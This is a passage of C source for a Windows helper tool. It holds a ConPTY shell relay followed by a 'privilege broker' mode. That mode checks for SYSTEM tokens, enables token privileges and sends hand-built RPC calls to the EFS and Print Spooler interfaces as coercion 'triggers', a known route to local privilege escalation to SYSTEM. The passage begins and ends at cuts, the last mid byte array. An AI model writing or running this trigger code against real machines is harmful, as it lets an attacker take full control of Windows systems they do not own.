            if (InterlockedCompareExchange(&ctx->child_exited, 0, 0) == 0) {
                TerminateProcess(ctx->hProcess, 1);
            }
            SetEvent(ctx->stdin_eof_evt);
            break;
        }
        uint8_t st = fh[0];
        uint32_t flen = hlp_be32(fh + 1);
        if (flen > 1024u * 1024u) {
            if (InterlockedCompareExchange(&ctx->child_exited, 0, 0) == 0) {
                TerminateProcess(ctx->hProcess, 1);
            }
            SetEvent(ctx->stdin_eof_evt);
            break;
        }
        uint8_t *fbuf = flen > 0 ? (uint8_t *)malloc(flen) : NULL;
        if (flen > 0 && (!fbuf || read_exact(fbuf, flen) != 0)) {
            free(fbuf);
            if (InterlockedCompareExchange(&ctx->child_exited, 0, 0) == 0) {
                TerminateProcess(ctx->hProcess, 1);
            }
            SetEvent(ctx->stdin_eof_evt);
            break;
        }
        EnterCriticalSection(&ctx->io_cs);
        if (!ctx->closed) {
            if (st == HLP_PTY_INPUT && flen > 0 && ctx->hPipeInWrite) {
                DWORD written = 0;
                (void)WriteFile(ctx->hPipeInWrite, fbuf, flen, &written, NULL);
            } else if (st == HLP_PTY_RESIZE && flen >= 4 && ctx->using_conpty && ctx->hPC) {
                COORD nsz;
                nsz.X = (SHORT)hlp_be16(fbuf);
                nsz.Y = (SHORT)hlp_be16(fbuf + 2);
                if (nsz.X > 0 && nsz.Y > 0) {
                    (void)g_api.ResizePseudoConsole(ctx->hPC, nsz);
                }
            } else if (st == HLP_PTY_SIGNAL && flen >= 1) {
                uint8_t sig = fbuf[0];
                if (sig == 2 && ctx->using_conpty && ctx->hPipeInWrite) {
                    uint8_t ctrl_c = 0x03;
                    DWORD written = 0;
                    (void)WriteFile(ctx->hPipeInWrite, &ctrl_c, 1, &written, NULL);
                } else if (sig == 2 || sig == 9 || sig == 15) {
                    TerminateProcess(ctx->hProcess, (sig == 9) ? 137u : 130u);
                }
            }
        }
        LeaveCriticalSection(&ctx->io_cs);
        free(fbuf);
        if (InterlockedCompareExchange(&ctx->child_exited, 0, 0) != 0) {
            break;
        }
    }
    return 0;
}

static int run_pty_windows(const uint8_t *payload, uint32_t payload_len) {
    init_win_apis();
    win_pty_spec_t spec;
    if (parse_win_pty_spec(payload, payload_len, &spec) != 0) {
        fprintf(stderr, "HLP_ERR:bad_frame:invalid PTY open metadata\n");
        return HLP_EXIT_BAD_FRAME;
    }

    for (uint16_t i = 0; i < spec.env_count; i++) {
        if (spec.envs[i].key && spec.envs[i].key[0] != '\0') {
            WCHAR *wk = utf8_to_wide(spec.envs[i].key, NULL);
            WCHAR *wv = utf8_to_wide(spec.envs[i].val ? spec.envs[i].val : "", NULL);
            if (wk && wv) SetEnvironmentVariableW(wk, wv);
            if (wk) HeapFree(GetProcessHeap(), 0, wk);
            if (wv) HeapFree(GetProcessHeap(), 0, wv);
        }
    }

    int can_conpty = (g_api.CreatePseudoConsole && g_api.ResizePseudoConsole &&
                      g_api.ClosePseudoConsole && g_api.InitializeProcThreadAttributeList &&
                      g_api.UpdateProcThreadAttribute && g_api.DeleteProcThreadAttributeList);

    HANDLE hPC = NULL;
    HANDLE hPipeInRead = NULL, hPipeInWrite = NULL;
    HANDLE hPipeOutRead = NULL, hPipeOutWrite = NULL;
    HANDLE hPipeErrRead = NULL, hPipeErrWrite = NULL;
    int using_conpty = 0;

    if (can_conpty) {
        SECURITY_ATTRIBUTES sa;
        ZeroMemory(&sa, sizeof(sa));
        sa.nLength = sizeof(sa);
        if (CreatePipe(&hPipeInRead, &hPipeInWrite, &sa, 0) &&
            CreatePipe(&hPipeOutRead, &hPipeOutWrite, &sa, 0)) {
            COORD sz;
            sz.X = (SHORT)spec.cols;
            sz.Y = (SHORT)spec.rows;
            if (SUCCEEDED(g_api.CreatePseudoConsole(sz, hPipeInRead, hPipeOutWrite, 0, &hPC))) {
                using_conpty = 1;
                CloseHandle(hPipeInRead); hPipeInRead = NULL;
                CloseHandle(hPipeOutWrite); hPipeOutWrite = NULL;
            } else {
                CloseHandle(hPipeInRead); CloseHandle(hPipeInWrite);
                CloseHandle(hPipeOutRead); CloseHandle(hPipeOutWrite);
                hPipeInRead = hPipeInWrite = hPipeOutRead = hPipeOutWrite = NULL;
            }
        }
    }

    if (!using_conpty) {
        if ((spec.flags & HLP_PTY_FLAG_ALLOW_PIPE_FALLBACK) == 0u) {
            free_win_pty_spec(&spec);
            fprintf(stderr, "HLP_ERR:pty_open_failed:ConPTY unavailable and pipe fallback disabled\n");
            return HLP_EXIT_UNSUPPORTED;
        }
        SECURITY_ATTRIBUTES sa;
        ZeroMemory(&sa, sizeof(sa));
        sa.nLength = sizeof(sa);
        sa.bInheritHandle = TRUE;
        if (!CreatePipe(&hPipeInRead, &hPipeInWrite, &sa, 0) ||
            !CreatePipe(&hPipeOutRead, &hPipeOutWrite, &sa, 0) ||
            !CreatePipe(&hPipeErrRead, &hPipeErrWrite, &sa, 0)) {
            if (hPipeInRead) CloseHandle(hPipeInRead);
            if (hPipeInWrite) CloseHandle(hPipeInWrite);
            if (hPipeOutRead) CloseHandle(hPipeOutRead);
            if (hPipeOutWrite) CloseHandle(hPipeOutWrite);
            if (hPipeErrRead) CloseHandle(hPipeErrRead);
            if (hPipeErrWrite) CloseHandle(hPipeErrWrite);
            free_win_pty_spec(&spec);
            fprintf(stderr, "HLP_ERR:pty_open_failed:CreatePipe failed\n");
            return HLP_EXIT_MEM_PROT;
        }
        SetHandleInformation(hPipeInWrite, HANDLE_FLAG_INHERIT, 0);
        SetHandleInformation(hPipeOutRead, HANDLE_FLAG_INHERIT, 0);
        SetHandleInformation(hPipeErrRead, HANDLE_FLAG_INHERIT, 0);
    }

    WCHAR *wcmd = utf8_to_wide(spec.shell, NULL);
    WCHAR *wcwd = (spec.cwd && spec.cwd[0] != '\0') ? utf8_to_wide(spec.cwd, NULL) : NULL;

    PROCESS_INFORMATION pi;
    ZeroMemory(&pi, sizeof(pi));
    BOOL created = FALSE;

    if (using_conpty) {
        SIZE_T attr_sz = 0;
        g_api.InitializeProcThreadAttributeList(NULL, 1, 0, &attr_sz);
        PVOID attr_list = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, attr_sz);
        if (attr_list && g_api.InitializeProcThreadAttributeList(attr_list, 1, 0, &attr_sz) &&
            g_api.UpdateProcThreadAttribute(attr_list, 0, PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE, hPC, sizeof(hPC), NULL, NULL)) {
            hlp_startupinfoexw_t siex;
            ZeroMemory(&siex, sizeof(siex));
            siex.StartupInfo.cb = sizeof(siex);
            siex.lpAttributeList = attr_list;
            created = CreateProcessW(NULL, wcmd, NULL, NULL, FALSE, EXTENDED_STARTUPINFO_PRESENT, NULL, wcwd, &siex.StartupInfo, &pi);
            g_api.DeleteProcThreadAttributeList(attr_list);
        }
        if (attr_list) HeapFree(GetProcessHeap(), 0, attr_list);
    } else {
        STARTUPINFOW si;
        ZeroMemory(&si, sizeof(si));
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESTDHANDLES;
        si.hStdInput = hPipeInRead;
        si.hStdOutput = hPipeOutWrite;
        si.hStdError = hPipeErrWrite;
        created = CreateProcessW(NULL, wcmd, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, wcwd, &si, &pi);
        CloseHandle(hPipeInRead); hPipeInRead = NULL;
        CloseHandle(hPipeOutWrite); hPipeOutWrite = NULL;
        CloseHandle(hPipeErrWrite); hPipeErrWrite = NULL;
    }

    if (wcmd) HeapFree(GetProcessHeap(), 0, wcmd);
    if (wcwd) HeapFree(GetProcessHeap(), 0, wcwd);

    if (!created) {
        DWORD err = GetLastError();
        if (hPC) g_api.ClosePseudoConsole(hPC);
        if (hPipeInWrite) CloseHandle(hPipeInWrite);
        if (hPipeOutRead) CloseHandle(hPipeOutRead);
        if (hPipeErrRead) CloseHandle(hPipeErrRead);
        free_win_pty_spec(&spec);
        fprintf(stderr, "HLP_ERR:pty_spawn_failed:CreateProcessW err=%lu\n", err);
        return HLP_EXIT_MEM_PROT;
    }

    InitializeCriticalSection(&g_pty_out_cs);
    {
        char ready_json[1280];
        int jlen = snprintf(ready_json, sizeof(ready_json),
                            "{\"pty_mode\":\"%s\",\"pid\":%lu,\"shell\":\"%s\",\"cols\":%u,\"rows\":%u}",
                            using_conpty ? "conpty" : "pipe",
                            pi.dwProcessId,
                            spec.shell,
                            (unsigned)spec.cols,
                            (unsigned)spec.rows);
        if (jlen < 0) jlen = 0;
        if ((size_t)jlen >= sizeof(ready_json)) jlen = (int)(sizeof(ready_json) - 1);
        pty_send_frame(HLP_PTY_READY, (const uint8_t *)ready_json, (uint32_t)jlen);
    }

    pty_drain_ctx_t out_ctx = { hPipeOutRead };
    pty_drain_ctx_t err_ctx = { hPipeErrRead };
    HANDLE t_out = CreateThread(NULL, 0, pty_pipe_reader_thread, &out_ctx, 0, NULL);
    HANDLE t_err = hPipeErrRead ? CreateThread(NULL, 0, pty_pipe_reader_thread, &err_ctx, 0, NULL) : NULL;

    pty_stdin_ctx_t *in_ctx = (pty_stdin_ctx_t *)calloc(1, sizeof(pty_stdin_ctx_t));
    HANDLE stdin_eof_evt = CreateEventW(NULL, TRUE, FALSE, NULL);
    if (!in_ctx || !stdin_eof_evt) {
        if (stdin_eof_evt) CloseHandle(stdin_eof_evt);
        free(in_ctx);
        TerminateProcess(pi.hProcess, 1);
        if (hPC) g_api.ClosePseudoConsole(hPC);
        if (hPipeInWrite) CloseHandle(hPipeInWrite);
        if (t_out) { WaitForSingleObject(t_out, 2000); CloseHandle(t_out); }
        if (t_err) { WaitForSingleObject(t_err, 2000); CloseHandle(t_err); }
        if (hPipeOutRead) CloseHandle(hPipeOutRead);
        if (hPipeErrRead) CloseHandle(hPipeErrRead);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        DeleteCriticalSection(&g_pty_out_cs);
        free_win_pty_spec(&spec);
        return HLP_EXIT_MEM_PROT;
    }

    InitializeCriticalSection(&in_ctx->io_cs);
    in_ctx->hPC = hPC;
    in_ctx->hPipeInWrite = hPipeInWrite;
    in_ctx->hProcess = pi.hProcess;
    in_ctx->stdin_eof_evt = stdin_eof_evt;
    in_ctx->using_conpty = using_conpty;
    in_ctx->closed = 0;
    in_ctx->child_exited = 0;

    HANDLE t_in = CreateThread(NULL, 0, pty_stdin_reader_thread, in_ctx, 0, NULL);
    if (!t_in) {
        TerminateProcess(pi.hProcess, 1);
    } else {
        HANDLE wait_handles[2] = { pi.hProcess, stdin_eof_evt };
        DWORD wr = WaitForMultipleObjects(2, wait_handles, FALSE, INFINITE);
        if (wr == WAIT_OBJECT_0 + 1) {
            WaitForSingleObject(pi.hProcess, 3000);
        }
    }

    InterlockedExchange(&in_ctx->child_exited, 1);
    DWORD exit_code = 0;
    (void)GetExitCodeProcess(pi.hProcess, &exit_code);

    EnterCriticalSection(&in_ctx->io_cs);
    in_ctx->closed = 1;
    if (hPC) {
        g_api.ClosePseudoConsole(hPC);
        hPC = NULL;
        in_ctx->hPC = NULL;
    }
    if (hPipeInWrite) {
        CloseHandle(hPipeInWrite);
        hPipeInWrite = NULL;
        in_ctx->hPipeInWrite = NULL;
    }
    LeaveCriticalSection(&in_ctx->io_cs);

    if (t_out) { WaitForSingleObject(t_out, 5000); CloseHandle(t_out); }
    if (t_err) { WaitForSingleObject(t_err, 5000); CloseHandle(t_err); }
    if (hPipeOutRead) CloseHandle(hPipeOutRead);
    if (hPipeErrRead) CloseHandle(hPipeErrRead);

    uint8_t exit_pl[4];
    hlp_write_be32(exit_pl, (uint32_t)exit_code);
    pty_send_frame(HLP_PTY_EXIT, exit_pl, sizeof(exit_pl));

    if (t_in) {
        if (g_api.CancelSynchronousIo) {
            (void)g_api.CancelSynchronousIo(t_in);
        }
        if (WaitForSingleObject(t_in, 500) == WAIT_OBJECT_0) {
            CloseHandle(t_in);
            CloseHandle(stdin_eof_evt);
            DeleteCriticalSection(&in_ctx->io_cs);
            free(in_ctx);
        } else {
            /* t_in remains blocked in synchronous stdin ReadFile until process exit; keep in_ctx alive */
            CloseHandle(t_in);
        }
    } else {
        CloseHandle(stdin_eof_evt);
        DeleteCriticalSection(&in_ctx->io_cs);
        free(in_ctx);
    }

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    DeleteCriticalSection(&g_pty_out_cs);
    free_win_pty_spec(&spec);
    return 0;
}

/* ---------- Win32 Privilege Broker Mode (HLP_MODE_PRIV_BROKER = 6) ---------- */

typedef struct {
    char *key;
    uint8_t *val;
    uint32_t val_len;
} broker_kv_t;

typedef struct {
    broker_kv_t items[32];
    size_t count;
} broker_msg_t;

static void broker_msg_free(broker_msg_t *m) {
    for (size_t i = 0; i < m->count; i++) {
        free(m->items[i].key);
        free(m->items[i].val);
    }
    m->count = 0;
}

static void broker_msg_put(broker_msg_t *m, const char *k, const void *v, uint32_t vlen) {
    if (m->count >= 32) return;
    m->items[m->count].key = _strdup(k);
    m->items[m->count].val = vlen > 0 ? (uint8_t *)malloc(vlen + 1u) : (uint8_t *)calloc(1, 1);
    if (vlen > 0 && v && m->items[m->count].val) {
        memcpy(m->items[m->count].val, v, vlen);
        m->items[m->count].val[vlen] = '\0';
    }
    m->items[m->count].val_len = vlen;
    m->count++;
}

static void broker_msg_put_str(broker_msg_t *m, const char *k, const char *s) {
    if (!s) s = "";
    broker_msg_put(m, k, s, (uint32_t)strlen(s));
}

static void broker_msg_put_i64(broker_msg_t *m, const char *k, int64_t v) {
    char buf[32];
    snprintf(buf, sizeof(buf), "%lld", (long long)v);
    broker_msg_put_str(m, k, buf);
}

static const char *broker_msg_get_str(const broker_msg_t *m, const char *k, const char *defval) {
    for (size_t i = 0; i < m->count; i++) {
        if (m->items[i].key && strcmp(m->items[i].key, k) == 0 && m->items[i].val) {
            return (const char *)m->items[i].val;
        }
    }
    return defval;
}

static int broker_read_req(uint8_t *out_type, uint32_t *out_seq, broker_msg_t *out_msg) {
    ZeroMemory(out_msg, sizeof(*out_msg));
    uint8_t len_buf[4];
    if (read_exact(len_buf, 4) != 0) return -1;
    uint32_t body_len = hlp_be32(len_buf);
    if (body_len < 7u || body_len > 2u * 1024u * 1024u) return -2;
    uint8_t *body = (uint8_t *)malloc(body_len);
    if (!body || read_exact(body, body_len) != 0) {
        free(body);
        return -1;
    }
    *out_type = body[0];
    *out_seq = hlp_be32(body + 1);
    uint16_t kv_cnt = hlp_be16(body + 5);
    size_t off = 7u;
    for (uint16_t i = 0; i < kv_cnt && off + 2u <= body_len; i++) {
        uint16_t klen = hlp_be16(body + off); off += 2u;
        if (off + klen + 4u > body_len) break;
        char *key = (char *)malloc((size_t)klen + 1u);
        if (!key) break;
        memcpy(key, body + off, klen);
        key[klen] = '\0';
        off += klen;
        uint32_t vlen = hlp_be32(body + off); off += 4u;
        if (off + vlen > body_len) { free(key); break; }
        broker_msg_put(out_msg, key, body + off, vlen);
        free(key);
        off += vlen;
    }
    free(body);
    return 0;
}

static void broker_write_resp(uint8_t req_type, uint32_t seq, const broker_msg_t *msg) {
    uint32_t body_len = 7u;
    for (size_t i = 0; i < msg->count; i++) {
        body_len += 2u + (uint32_t)strlen(msg->items[i].key) + 4u + msg->items[i].val_len;
    }
    uint8_t *pkt = (uint8_t *)malloc(4u + body_len);
    if (!pkt) return;
    hlp_write_be32(pkt, body_len);
    pkt[4] = (uint8_t)(req_type | HLP_BROKER_RESP_BIT);
    hlp_write_be32(pkt + 5, seq);
    hlp_write_be16(pkt + 9, (uint16_t)msg->count);
    size_t off = 11u;
    for (size_t i = 0; i < msg->count; i++) {
        uint16_t klen = (uint16_t)strlen(msg->items[i].key);
        hlp_write_be16(pkt + off, klen); off += 2u;
        memcpy(pkt + off, msg->items[i].key, klen); off += klen;
        hlp_write_be32(pkt + off, msg->items[i].val_len); off += 4u;
        if (msg->items[i].val_len > 0 && msg->items[i].val) {
            memcpy(pkt + off, msg->items[i].val, msg->items[i].val_len);
            off += msg->items[i].val_len;
        }
    }
    (void)write_exact_fd(_fileno(stdout), pkt, 4u + body_len);
    free(pkt);
}

static int enable_privilege(const char *priv_name) {
    if (!g_api.OpenProcessToken || !g_api.LookupPrivilegeValueA || !g_api.AdjustTokenPrivileges) return 0;
    HANDLE tok = NULL;
    if (!g_api.OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok)) return 0;
    LUID luid;
    if (!g_api.LookupPrivilegeValueA(NULL, priv_name, &luid)) {
        CloseHandle(tok);
        return 0;
    }
    TOKEN_PRIVILEGES tp;
    ZeroMemory(&tp, sizeof(tp));
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    SetLastError(0);
    BOOL ok = g_api.AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), NULL, NULL);
    DWORD err = GetLastError();
    CloseHandle(tok);
    return ok && err == 0;
}

static int get_token_user_sid_utf8(HANDLE tok, char *out_sid, size_t cap) {
    out_sid[0] = '\0';
    if (!g_api.GetTokenInformation || !g_api.ConvertSidToStringSidW) return 0;
    DWORD need = 0;
    g_api.GetTokenInformation(tok, TokenUser, NULL, 0, &need);
    if (need == 0 || need > 4096) return 0;
    uint8_t *buf = (uint8_t *)malloc(need);
    if (!buf) return 0;
    int ok = 0;
    if (g_api.GetTokenInformation(tok, TokenUser, buf, need, &need)) {
        TOKEN_USER *tu = (TOKEN_USER *)buf;
        LPWSTR wsid = NULL;
        if (g_api.ConvertSidToStringSidW(tu->User.Sid, &wsid) && wsid) {
            int n = WideCharToMultiByte(CP_UTF8, 0, wsid, -1, out_sid, (int)cap, NULL, NULL);
            LocalFree(wsid);
            ok = n > 0;
        }
    }
    free(buf);
    return ok;
}

static int is_system_primary_token(HANDLE tok) {
    if (!tok || tok == INVALID_HANDLE_VALUE || !g_api.GetTokenInformation) return 0;
    DWORD ttype = 0, need = 0;
    if (!g_api.GetTokenInformation(tok, TokenType, &ttype, sizeof(ttype), &need)) return 0;
    if (ttype != TokenPrimary) return 0;
    char sid[128];
    if (!get_token_user_sid_utf8(tok, sid, sizeof(sid))) return 0;
    return strcmp(sid, "S-1-5-18") == 0;
}

static int is_spooler_running(void) {
    if (!g_api.OpenSCManagerA || !g_api.OpenServiceA || !g_api.QueryServiceStatusEx || !g_api.CloseServiceHandle) return 0;
    SC_HANDLE scm = g_api.OpenSCManagerA(NULL, NULL, 0x0001u);
    if (!scm) return 0;
    SC_HANDLE svc = g_api.OpenServiceA(scm, "Spooler", 0x0004u);
    int running = 0;
    if (svc) {
        SERVICE_STATUS_PROCESS ssp;
        DWORD needed = 0;
        if (g_api.QueryServiceStatusEx(svc, SC_STATUS_PROCESS_INFO, (LPBYTE)&ssp, sizeof(ssp), &needed)) {
            running = (ssp.dwCurrentState == SERVICE_RUNNING);
        }
        g_api.CloseServiceHandle(svc);
    }
    g_api.CloseServiceHandle(scm);
    return running;
}

/* MIDL RPC structures for EFS / PrintSpooler triggers */
typedef struct {
    short CommOffset;
    short FaultOffset;
} hlp_comm_fault_offsets_t;

typedef struct {
    GUID SyntaxGuid;
    USHORT Major;
    USHORT Minor;
} hlp_rpc_syntax_id_t;

typedef struct {
    UINT Length;
    hlp_rpc_syntax_id_t InterfaceId;
    hlp_rpc_syntax_id_t TransferSyntax;
    PVOID DispatchTable;
    UINT RpcProtseqEndpointCount;
    PVOID RpcProtseqEndpoint;
    PVOID Reserved;
    PVOID InterpreterInfo;
    UINT Flags;
} hlp_rpc_client_interface_t;

typedef struct {
    PVOID Bind;
    PVOID Unbind;
} hlp_generic_binding_pair_t;

typedef struct {
    PVOID RpcInterfaceInformation;
    PVOID Allocate;
    PVOID Free;
    PVOID AutoBindHandle;
    PVOID NdrRundownRoutines;
    PVOID GenericBindingRoutinePairs;
    PVOID ExprEval;
    PVOID XmitQuintuple;
    const BYTE *FormatTypes;
    int CheckBounds;
    UINT Version;
    PVOID MallocFreeStruct;
    int MidlVersion;
    const hlp_comm_fault_offsets_t *CommFaultOffsets;
    PVOID UserMarshalQuadruple;
    PVOID NotifyRoutineTable;
    ULONG_PTR Flags;
    PVOID CsRoutineTables;
    PVOID ProxyServerInfo;
    PVOID ExprInfo;
} hlp_midl_stub_desc_t;

static PVOID WINAPI rpc_alloc(SIZE_T sz) { return malloc(sz); }
static void WINAPI rpc_free(PVOID p) { free(p); }

static volatile DWORD g_rpc_tid = 0;
static volatile DWORD g_rpc_seh_code = 0;

static LONG CALLBACK rpc_veh_handler(PEXCEPTION_POINTERS ep) {
    if (g_rpc_tid != 0 && GetCurrentThreadId() == g_rpc_tid && ep && ep->ExceptionRecord) {
        DWORD code = ep->ExceptionRecord->ExceptionCode;
        if (code != EXCEPTION_BREAKPOINT && code != EXCEPTION_SINGLE_STEP) {
            g_rpc_seh_code = code;
            ExitThread(1);
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

static const GUID NDR_TRANSFER_SYNTAX = { 0x8A885D04u, 0x1CEBu, 0x11C9u, { 0x9F, 0xE8, 0x08, 0x00, 0x2B, 0x10, 0x48, 0x60 } };
static const GUID EFS_IFACE_GUID      = { 0xc681d488u, 0xd850u, 0x11d0u, { 0x8c, 0x52, 0x00, 0xc0, 0x4f, 0xd9, 0x0f, 0x7e } };
static const GUID SPOOL_IFACE_GUID    = { 0x12345678u, 0x1234u, 0xabcd,  { 0xef, 0x00, 0x01, 0x23, 0x45, 0x67, 0x89, 0xab } };

typedef struct {
    int mode; /* 0 = efs EncryptFile, 1 = efs OpenFileRaw, 2 = spool */
    WCHAR param[512];
    WCHAR machine[128];
    int status;
    char err[256];
} rpc_trigger_ctx_t;

static PVOID CALLBACK spool_bind_cb(PVOID server) {
    if (!g_api.RpcStringBindingComposeW || !g_api.RpcBindingFromStringBindingW || !g_api.RpcStringFreeW) return NULL;
    WCHAR *bstr = NULL;
    PVOID binding = NULL;
    const WCHAR *srv = server ? (const WCHAR *)server : L"localhost";
    if (g_api.RpcStringBindingComposeW(NULL, L"ncacn_np", srv, L"\\pipe\\spoolss", NULL, &bstr) != 0) return NULL;
    if (g_api.RpcBindingFromStringBindingW(bstr, &binding) != 0) binding = NULL;
    if (bstr) g_api.RpcStringFreeW(&bstr);
    if (binding && g_api.RpcBindingSetOption) {
        g_api.RpcBindingSetOption(binding, 12u, 4000u);
    }
    return binding;
}

static void CALLBACK spool_unbind_cb(PVOID server, PVOID binding) {
    (void)server;
    if (binding && g_api.RpcBindingFree) g_api.RpcBindingFree(&binding);
}

static DWORD WINAPI rpc_trigger_thread(LPVOID arg) {
    rpc_trigger_ctx_t *ctx = (rpc_trigger_ctx_t *)arg;
    if (!g_api.NdrClientCall2 || !g_api.RpcStringBindingComposeW || !g_api.RpcBindingFromStringBindingW) {
        snprintf(ctx->err, sizeof(ctx->err), "rpcrt4 APIs unavailable");
        return 1;
    }

    static const BYTE efs_type_fmt[] = {
        0x00,0x00,0x00,0x00,0x11,0x04,0x02,0x00,0x30,0xa0,0x00,0x00,0x11,0x08,0x25,0x5c,0x00,0x00
    };
#if defined(_WIN64)
    static const BYTE efs_encrypt_fmt[] = {
        0x00,0x00,0x00,0x48,0x00,0x00,0x00,0x00,0x04,0x00,0x18,0x00,0x32,0x00,0x00,0x00,
        0x00,0x00,0x08,0x00,0x46,0x02,0x0a,0x41,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
        0x0b,0x01,0x08,0x00,0x0c,0x00,0x70,0x00,0x10,0x00,0x08,0x00
    };
    static const BYTE efs_open_fmt[] = {
        0x00,0x00,0x00,0x48,0x00,0x00,0x00,0x00,0x00,0x00,0x28,0x00,0x32,0x00,0x00,0x00,
        0x08,0x00,0x40,0x00,0x46,0x04,0x0a,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
        0x10,0x01,0x08,0x00,0x06,0x00,0x0b,0x01,0x10,0x00,0x0c,0x00,0x48,0x00,0x18,0x00,
        0x08,0x00,0x70,0x00,0x20,0x00,0x08,0x00,0x00,0x00
    };
#else
    static const BYTE efs_encrypt_fmt[] = {
        0x00,0x00,0x00,0x48,0x00,0x00,0x00,0x00,0x04,0x00,0x0c,0x00,0x32,0x00,0x00,0x00,
        0x00,0x00,0x08,0x00,0x46,0x02,0x08,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x0b,0x01,
        0x04,0x00,0x0c,0x00,0x70,0x00,0x08,0x00,0x08,0x00
    };
    static const BYTE efs_open_fmt[] = {
        0x00,0x00,0x00,0x48,0x00,0x00,0x00,0x00,0x00,0x00,0x14,0x00,0x32,0x00,0x00,0x00,
        0x08,0x00,0x40,0x00,0x46,0x04,0x08,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x10,0x01,
        0x04,0x00,0x06,0x00,0x0b,0x01,0x08,0x00,0x0c,0x00,0x48,0x00,0x0c,0x00,0x08,0x00,
        0x70,0x00,0x10,0x00,0x08,0x00,0x00,0x00
    };
#endif

    hlp_comm_fault_offsets_t cfo = { -1, -1 };
    hlp_rpc_client_interface_t iface;
    ZeroMemory(&iface, sizeof(iface));
    iface.Length = sizeof(iface);
    iface.InterfaceId.SyntaxGuid = (ctx->mode == 2) ? SPOOL_IFACE_GUID : EFS_IFACE_GUID;
    iface.InterfaceId.Major = 1;
    iface.TransferSyntax.SyntaxGuid = NDR_TRANSFER_SYNTAX;
    iface.TransferSyntax.Major = 2;

    hlp_generic_binding_pair_t gbp = { (PVOID)(uintptr_t)spool_bind_cb, (PVOID)(uintptr_t)spool_unbind_cb };

    g_rpc_seh_code = 0;
    g_rpc_tid = GetCurrentThreadId();
    PVOID veh = AddVectoredExceptionHandler(1, rpc_veh_handler);

    if (ctx->mode == 0 || ctx->mode == 1) {
        hlp_midl_stub_desc_t stub;
        ZeroMemory(&stub, sizeof(stub));
        stub.RpcInterfaceInformation = &iface;
        stub.Allocate = (PVOID)(uintptr_t)rpc_alloc;
        stub.Free = (PVOID)(uintptr_t)rpc_free;
        stub.FormatTypes = efs_type_fmt;
        stub.CheckBounds = 1;
        stub.Version = 0x50002u;
        stub.MidlVersion = 0x801026E;
        stub.CommFaultOffsets = &cfo;
        stub.Flags = 1u;

        WCHAR *bstr = NULL;
        PVOID binding = NULL;
        LONG st = g_api.RpcStringBindingComposeW(
            L"c681d488-d850-11d0-8c52-00c04fd90f7e",
            L"ncacn_np", L"localhost", L"\\pipe\\lsarpc", NULL, &bstr);
        if (st == 0) {
            st = g_api.RpcBindingFromStringBindingW(bstr, &binding);
            if (bstr) g_api.RpcStringFreeW(&bstr);
        }
        if (st == 0 && binding) {
            if (g_api.RpcBindingSetAuthInfoW) {
                (void)g_api.RpcBindingSetAuthInfoW(binding, L"localhost", 6u, 9u, NULL, 16u);
            }
            if (g_api.RpcBindingSetOption) {
                (void)g_api.RpcBindingSetOption(binding, 12u, 3000u);
            }
            if (ctx->mode == 0) {
                ctx->status = (int)(intptr_t)g_api.NdrClientCall2(&stub, (PVOID)(efs_encrypt_fmt + 2), binding, ctx->param);
            } else {
                PVOID rctx = NULL;
                ctx->status = (int)(intptr_t)g_api.NdrClientCall2(&stub, (PVOID)(efs_open_fmt + 2), binding, &rctx, ctx->param, (int)0);
            }
            if (g_api.RpcBindingFree) g_api.RpcBindingFree(&binding);
        } else {
            ctx->status = (int)st;
            snprintf(ctx->err, sizeof(ctx->err), "EFSRPC binding failed (%ld)", (long)st);
        }
    } else {
        /* Spooler OpenPrinter + RemoteFindFirstPrinterChangeNotificationEx using compact proc formats */
#if defined(_WIN64)
        /* OpenPrinter (opnum 1, x64) + RemoteFindFirst (opnum 65, x64) minimal MIDL strings */
        static const BYTE spool_open_proc[] = {
            0x00,0x48,0x00,0x00,0x00,0x00,0x01,0x00,0x30,0x00,0x31,0x08,0x00,0x00,0x00,0x5c,
            0x08,0x00,0x40,0x00,0x46,0x06,0x0a,0x05,0x00,0x00,0x01,0x00,0x00,0x00,0x00,0x00,
            0x0b,0x00,0x00,0x00,0x02,0x00,0x10,0x01,0x08,0x00,0x0a,0x00,0x0b,0x00,0x10,0x00,
            0x02,0x00,0x0b,0x01,0x18,0x00,0x1e,0x00,0x48,0x00,0x20,0x00,0x08,0x00,0x70,0x00,
            0x28,0x00,0x08,0x00
        };
        static const BYTE spool_find_proc[] = {
            0x00,0x48,0x00,0x00,0x00,0x00,0x41,0x00,0x38,0x00,0x30,0x40,0x00,0x00,0x00,0x00,
            0x3c,0x00,0x08,0x00,0x46,0x07,0x0a,0x05,0x00,0x00,0x01,0x00,0x00,0x00,0x00,0x00,
            0x08,0x00,0x00,0x00,0x36,0x00,0x48,0x00,0x08,0x00,0x08,0x00,0x48,0x00,0x10,0x00,
            0x08,0x00,0x0b,0x00,0x18,0x00,0x02,0x00,0x48,0x00,0x20,0x00,0x08,0x00,0x0b,0x00,
            0x28,0x00,0x3a,0x00,0x70,0x00,0x30,0x00,0x08,0x00
        };
        static const BYTE spool_type_fmt[] = {
            0x00,0x00,0x12,0x08,0x25,0x5c,0x11,0x04,0x02,0x00,0x30,0xa0,0x00,0x00,0x11,0x00,
            0x0e,0x00,0x1b,0x00,0x01,0x00,0x19,0x00,0x00,0x00,0x01,0x00,0x01,0x5b,0x1a,0x03,
            0x10,0x00,0x00,0x00,0x06,0x00,0x08,0x40,0x36,0x5b,0x12,0x00,0xe6,0xff,0x11,0x04,
            0x02,0x00,0x30,0xe1,0x00,0x00,0x30,0x41,0x00,0x00,0x12,0x00,0x38,0x00,0x1b,0x01,
            0x02,0x00,0x19,0x00,0x0c,0x00,0x01,0x00,0x06,0x5b,0x1a,0x03,0x18,0x00,0x00,0x00,
